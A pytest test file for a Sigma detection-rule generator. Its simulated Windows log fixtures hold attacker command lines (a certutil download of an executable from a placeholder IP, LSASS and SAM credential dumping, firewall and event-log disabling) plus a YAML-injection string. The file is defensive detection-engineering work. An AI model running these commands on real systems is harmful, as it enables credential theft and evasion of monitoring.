"""Sigma candidate templates for the endpoint-attack-v4 findings (2026-12-07): portable rules from constants only, tested against the
case's own record plus benign look-alikes, an abstention when the evidence lacks what the rule needs, and hostile evidence text that
cannot reach or reshape the rule."""

import types
import uuid

import pytest
import yaml

from app.modules.correlation.workflow import analyze
from app.modules.detection_engineering.sigma import generator as G
from app.modules.detection_engineering.validation.validator import rule_matches, validate_rule

S32 = "C:\\Windows\\System32\\"


def _sysmon(i, eid="1", **f):
    return {"SourceName": "Microsoft-Windows-Sysmon", "Channel": "Microsoft-Windows-Sysmon/Operational", "Hostname": "ws-fin-07",
            "EventID": eid, "UtcTime": f"2026-01-02 03:04:{i:02d}.000", "ProcessGuid": "{00000000-0000-0000-0000-00000000%04d}" % i,
            "ProcessId": str(100 + i), "User": "LAB\\carol", **f}


def _security(eid, **f):
    return {"SourceName": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Hostname": "dc01", "EventID": eid,
            "TimeCreated": "2026-01-02T03:04:05.000Z", **f}


def _run(records):
    result = analyze(records, digests=[None] * len(records), event_keys=[uuid.uuid4() for _ in records])
    return G.detection_candidates("case-1", result)


EXPLORER = "C:\\Windows\\explorer.exe"
CASES = [
    ("T1105", "EP-T1105-CERTUTIL-DOWNLOAD-IN-COMMAND", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "cmd.exe", CommandLine="cmd.exe /c certutil -urlcache -split -f http://198.51.100.7/a.exe C:\\Users\\carol\\a.exe",
              ParentImage=EXPLORER)]),
    ("T1003.001", "EP-T1003.001-LSASS-DUMP-FILE", {"category": "file_event", "product": "windows"},
     [_sysmon(1, "11", Image="C:\\Users\\carol\\t.exe", TargetFilename="C:\\Users\\carol\\lsass_ws-fin-07.dmp")]),
    ("T1003.002", "EP-T1003.002-HIVE-FILE-COPY", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "cmd.exe", ParentImage=EXPLORER,
              CommandLine="cmd /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\SAM C:\\Users\\carol\\s")]),
    ("T1003.006", "EP-T1003.006-DCSYNC-REPLICATION-RIGHT", {"product": "windows", "service": "security"},
     [_security("4662", SubjectUserName="carol", SubjectDomainName="LAB", Properties="%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}")]),
    ("T1036.005", "EP-T1036.005-OS-PROCESS-NAME-OUTSIDE-WINDOWS", {"category": "process_creation", "product": "windows"},
     [_security("4688", SubjectUserName="carol", NewProcessName="C:\\Users\\carol\\svchost.exe", CommandLine="svchost.exe -k x")]),
    ("T1135", "EP-T1135-NET-VIEW-OR-SHARE", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "net.exe", CommandLine="net view \\\\fs-carol", ParentImage=EXPLORER)]),
    ("T1053.005", "EP-T1053.005-TASK-REGISTERED-EVENT", {"product": "windows", "service": "security"},
     [_security("4698", SubjectUserName="carol", SubjectDomainName="LAB", TaskName="\\CarolUpdater")]),
    ("T1562.002", "EP-T1562.002-EVENTLOG-REGISTRY", {"category": "registry_set", "product": "windows"},
     [_sysmon(1, "13", Image=S32 + "reg.exe", EventType="SetValue",
              TargetObject="HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Start", Details="DWORD (0x00000004)")]),
    ("T1562.002", "EP-T1562.002-EVENTLOG-REGISTRY", {"category": "registry_add", "product": "windows"},
     [_sysmon(1, "12", Image=S32 + "reg.exe", EventType="CreateKey", TargetObject="HKLM\\System\\CurrentControlSet\\Control\\MiniNt")]),
    ("T1562.002", "EP-T1562.002-EVENTLOG-REGISTRY", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "reg.exe", ParentImage=EXPLORER,
              CommandLine="reg add HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security /v File /t REG_SZ /d C:\\Users\\carol\\x.evtx /f")]),
    ("T1562.004", "EP-T1562.004-FIREWALL-OPEN-OR-OFF", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "netsh.exe", CommandLine="netsh advfirewall set allprofiles state off", ParentImage=EXPLORER)]),
    ("T1505.003", "EP-T1505.003-WEB-SERVER-SPAWNS-SHELL", {"category": "process_creation", "product": "windows"},
     [_sysmon(1, Image=S32 + "cmd.exe", CommandLine="cmd /c whoami", ParentImage=S32 + "inetsrv\\w3wp.exe")]),
]


@pytest.mark.parametrize("technique,rule_id,logsource,records", CASES)
def test_each_v4_finding_becomes_a_validated_portable_candidate(technique, rule_id, logsource, records):
    out = _run(records)
    c = next(c for c in out["candidates"] if c["rule_id"] == rule_id)
    assert c["technique_id"] == technique and c["state"] == "VALIDATED", (c["validation"], [(t["name"], t["passed"]) for t in c["tests"]])
    rule = c["rule"]
    assert rule["logsource"] == logsource
    assert rule["status"] == "experimental" and rule["level"] == "informational" and rule["author"] == "AISOP candidate (not reviewed)"
    assert f"attack.{technique.lower()}" in rule["tags"]
    assert rule["falsepositives"] and "Requires analyst review" in rule["description"]
    assert validate_rule(yaml.safe_load(c["sigma_yaml"]))["passed"] and yaml.safe_load(c["sigma_yaml"]) == rule
    assert c["tests"][0]["from_evidence"] and c["tests"][0]["kind"] == "positive"
    assert sum(t["kind"] == "negative" for t in c["tests"]) == 3 and all(t["passed"] for t in c["tests"])
    detection = yaml.safe_dump(rule["detection"]).lower()
    for victim_value in ("ws-fin-07", "carol", "198.51.100", "dc01"):
        assert victim_value not in detection
    assert len(c["evidence"]) == 1 and len(c["evidence"][0]["raw_sha256"]) == 64


def test_every_v4_mapping_rule_has_a_template():
    from app.modules.correlation.mitre_endpoint import ENDPOINT_RULES
    v4 = [r.rule_id for r in ENDPOINT_RULES][-10:]
    assert v4[0] == "EP-T1105-CERTUTIL-DOWNLOAD-IN-COMMAND" and all(r in G._TEMPLATES for r in v4)


def test_template_name_lists_match_the_mapping_rules():
    from app.modules.correlation.mitre_endpoint import _CORE_PROCESS_NAMES, _INTERPRETERS
    assert {p.strip("\\").lower() for p in G.CORE_PROCESS_SHOWN} == set(_CORE_PROCESS_NAMES)
    assert {c.strip("\\").lower() for c in G.WMI_CHILDREN} == set(_INTERPRETERS)


def test_certutil_own_record_keeps_the_narrow_rule_and_the_broad_one_abstains():
    out = _run([_sysmon(1, Image=S32 + "certutil.exe", CommandLine="certutil -urlcache -f https://198.51.100.9/t.exe t.exe", ParentImage=EXPLORER)])
    assert [c["rule_id"] for c in out["candidates"] if c["technique_id"] == "T1105"] == ["EP-T1105-CERTUTIL-DOWNLOAD"]
    assert any(a["rule_id"] == "EP-T1105-CERTUTIL-DOWNLOAD-IN-COMMAND" and a["reason_code"] == "COVERED_BY_ANOTHER_RULE" for a in out["abstentions"])


def test_certutil_in_a_shell_without_a_web_address_abstains():
    out = _run([_sysmon(1, Image=S32 + "cmd.exe", CommandLine="cmd /c certutil -urlcache -f \\\\10.0.0.5\\s\\a.exe a.exe", ParentImage=EXPLORER)])
    assert not [c for c in out["candidates"] if c["technique_id"] == "T1105"]
    assert ("T1105", "NO_WEB_ADDRESS") in {(a["technique_id"], a["reason_code"]) for a in out["abstentions"]}


@pytest.mark.parametrize("rule_id,records", [
    ("EP-T1003.001-LSASS-DUMP-FILE", [_sysmon(1, "11", Image="C:\\x\\t.exe", TargetFilename="lsass.dmp")]),  # no folder: rule needs \lsass
    ("EP-T1505.003-WEB-SERVER-SPAWNS-SHELL", [_sysmon(1, Image=S32 + "cmd.exe", CommandLine="cmd /c whoami", ParentImage="w3wp.exe")]),
    ("EP-T1562.002-EVENTLOG-REGISTRY", [_sysmon(1, Image=S32 + "reg.exe", ParentImage=EXPLORER,
                                                CommandLine="reg add HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security /v \"File\" /d x /f")]),
])
def test_a_record_the_portable_rule_would_miss_abstains_instead_of_drafting(rule_id, records):
    out = _run(records)
    assert not [c for c in out["candidates"] if c["rule_id"] == rule_id]
    assert any(a["rule_id"] == rule_id and a["reason_code"] == "OBSERVED_FORM_NOT_COVERED" for a in out["abstentions"])


def test_the_security_and_file_rules_do_not_match_their_look_alikes():
    task = next(c for c in _run(CASES[6][3])["candidates"] if c["technique_id"] == "T1053.005")["rule"]
    assert not rule_matches(task, {"EventID": "4698", "SubjectUserName": "WS01$"})
    assert rule_matches(task, {"EventID": "4702", "SubjectUserName": "LAB\\x"})
    dump = next(c for c in _run(CASES[1][3])["candidates"] if c["technique_id"] == "T1003.001")["rule"]
    assert not rule_matches(dump, {"TargetFilename": "C:\\WER\\lsass.exe.dmp", "Image": S32 + "WerFault.exe"})


# ---- direct template calls: missing fields and hostile values (evidence text is untrusted)

def _event(**kw):
    base = dict(event_key=uuid.uuid4(), process_name=None, command_line=None, source_fields=(), source_type="sysmon", source_event_id="1",
                user="LAB\\carol", host="ws1", evidence_type="", raw_sha256="0" * 64)
    return types.SimpleNamespace(**{**base, **kw})


def _mapping(rule_id, technique, ev):
    return types.SimpleNamespace(rule_id=rule_id, technique_id=technique, tactics=("defense-evasion",), evidence_keys=(ev.event_key,))


HOSTILE = "\"'\n\r\ncondition: 'true'\ndetection: {}\n- &a *a # {x: [y]} | > %TAG ! @`" + "A" * 10000

# (template, rule_id, technique, benign event fields, hostile event fields, missing-field event fields)
DIRECT = [
    (G._certutil_in_command_candidate, "EP-T1105-CERTUTIL-DOWNLOAD-IN-COMMAND", "T1105",
     dict(process_name="cmd.exe", command_line="cmd /c certutil -urlcache -f http://x.test/a a"),
     dict(process_name="cmd.exe", command_line="cmd /c certutil -urlcache -f http://x.test/" + HOSTILE),
     dict(process_name="cmd.exe", command_line=None)),
    (G._lsass_dump_file_candidate, "EP-T1003.001-LSASS-DUMP-FILE", "T1003.001",
     dict(process_name="t.exe", source_event_id="11", source_fields=(("TargetFilename", "C:\\x\\lsass.dmp"), ("Image", "C:\\x\\t.exe"))),
     dict(process_name="t.exe", source_event_id="11", source_fields=(("TargetFilename", "C:\\x\\lsass" + HOSTILE + ".dmp"), ("Image", HOSTILE))),
     dict(process_name="t.exe", source_event_id="11", source_fields=(("Image", "C:\\x\\t.exe"),))),
    (G._masquerade_candidate, "EP-T1036.005-OS-PROCESS-NAME-OUTSIDE-WINDOWS", "T1036.005",
     dict(process_name="svchost.exe", source_type="windows_security", source_event_id="4688",
          source_fields=(("NewProcessName", "C:\\Users\\x\\svchost.exe"),)),
     dict(process_name="svchost.exe", source_type="windows_security", source_event_id="4688",
          source_fields=(("NewProcessName", "C:\\Users\\" + HOSTILE + "\\svchost.exe"),)),
     dict(process_name="svchost.exe", source_type="windows_security", source_event_id="4688", command_line="svchost.exe -k x")),
    (G._web_shell_candidate, "EP-T1505.003-WEB-SERVER-SPAWNS-SHELL", "T1505.003",
     dict(process_name="cmd.exe", source_fields=(("ParentImage", S32 + "inetsrv\\w3wp.exe"),)),
     dict(process_name="cmd.exe", command_line=HOSTILE, source_fields=(("ParentImage", "C:\\" + HOSTILE + "\\w3wp.exe"),)),
     dict(process_name="cmd.exe")),
    (G._security_candidate, "EP-T1053.005-TASK-REGISTERED-EVENT", "T1053.005",
     dict(source_type="windows_security", source_event_id="4698", source_fields=(("TaskName", "\\T"),)),
     dict(source_type="windows_security", source_event_id="4698", user=HOSTILE, source_fields=(("TaskName", HOSTILE),)),
     dict(source_type="windows_security", source_event_id="4698", user=None)),
    (G._security_candidate, "EP-T1003.006-DCSYNC-REPLICATION-RIGHT", "T1003.006",
     dict(source_type="windows_security", source_event_id="4662", source_fields=(("Properties", "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"),)),
     dict(source_type="windows_security", source_event_id="4662", user=HOSTILE,
          source_fields=(("Properties", HOSTILE + "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"),)),
     dict(source_type="windows_security", source_event_id="4662", user=None)),
    (G._eventlog_registry_candidate, "EP-T1562.002-EVENTLOG-REGISTRY", "T1562.002",
     dict(source_event_id="13", source_fields=(("TargetObject", "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security\\File"),)),
     dict(source_event_id="13", source_fields=(("TargetObject", "HKLM\\Services\\EventLog\\" + HOSTILE + "\\File"), ("Details", HOSTILE))),
     dict(source_event_id="13", process_name="reg.exe")),
    (G._command_line_candidate, "EP-T1562.004-FIREWALL-OPEN-OR-OFF", "T1562.004",
     dict(process_name="netsh.exe", command_line="netsh advfirewall firewall add rule name=x dir=in action=allow"),
     dict(process_name="netsh.exe", command_line="netsh advfirewall firewall add rule name=" + HOSTILE),
     dict(process_name="netsh.exe")),
    (G._command_line_candidate, "EP-T1135-NET-VIEW-OR-SHARE", "T1135",
     dict(process_name="net.exe", command_line="net view"), dict(process_name="net.exe", command_line="net view \\\\" + HOSTILE),
     dict(process_name="net.exe")),
    (G._command_line_candidate, "EP-T1003.002-HIVE-FILE-COPY", "T1003.002",
     dict(process_name="esentutl.exe", command_line="esentutl /y /vss C:\\Windows\\System32\\config\\SYSTEM /d C:\\t\\s"),
     dict(process_name="esentutl.exe", command_line="esentutl /y /vss C:\\Windows\\System32\\config\\SYSTEM /d " + HOSTILE),
     dict(process_name="esentutl.exe")),
]


def _call(template, rule_id, technique, fields):
    ev = _event(**fields)
    return template("case-1", _mapping(rule_id, technique, ev), [], [], (ev,))


@pytest.mark.parametrize("template,rule_id,technique,benign,hostile,missing", DIRECT, ids=[d[1] for d in DIRECT])
def test_hostile_evidence_never_reaches_or_reshapes_the_rule(template, rule_id, technique, benign, hostile, missing):
    clean, code = _call(template, rule_id, technique, benign)
    assert code is None, code
    bad, code = _call(template, rule_id, technique, hostile)
    assert code is None, code
    text = G.serialize(bad["rule"])
    assert text == G.serialize(clean["rule"])  # same rule, same id: no evidence value is in it
    assert "AAAAAAAAAA" not in text and "condition: 'true'" not in text
    assert all(len(v) <= 512 for sel in bad["rule"]["detection"].values() if isinstance(sel, dict)
               for vs in sel.values() for v in (vs if isinstance(vs, list) else [vs]))
    assert validate_rule(yaml.safe_load(text))["passed"] and yaml.safe_load(text) == bad["rule"]
    assert bad["tests"][0]["from_evidence"] and rule_matches(bad["rule"], bad["tests"][0]["event"])


@pytest.mark.parametrize("template,rule_id,technique,benign,hostile,missing", DIRECT, ids=[d[1] for d in DIRECT])
def test_no_template_emits_when_the_evidence_lacks_the_required_fields(template, rule_id, technique, benign, hostile, missing):
    built, code = _call(template, rule_id, technique, missing)
    assert built is None and code in G.ABSTAIN_TEXT
    built, code = template("case-1", types.SimpleNamespace(rule_id=rule_id, technique_id=technique, tactics=(), evidence_keys=()), [], [], ())
    assert built is None and code == "NO_TEMPLATE"


def test_the_validator_knows_the_new_log_sources_and_still_blocks_unknown_fields():
    base = {"title": "t", "id": str(uuid.uuid4()), "status": "experimental", "level": "informational", "tags": [], "falsepositives": []}
    ok = {**base, "logsource": {"product": "windows", "service": "security"}, "detection": {"s": {"EventID": "4698"}, "condition": "s"}}
    assert validate_rule(ok)["passed"]
    no_service = {**ok, "logsource": {"product": "windows"}}
    assert not validate_rule(no_service)["passed"]
    unknown = {**base, "logsource": {"category": "file_event", "product": "windows"},
               "detection": {"s": {"CommandLine": "x"}, "condition": "s"}}
    assert validate_rule(unknown)["unsupported_fields"] == ["CommandLine"]
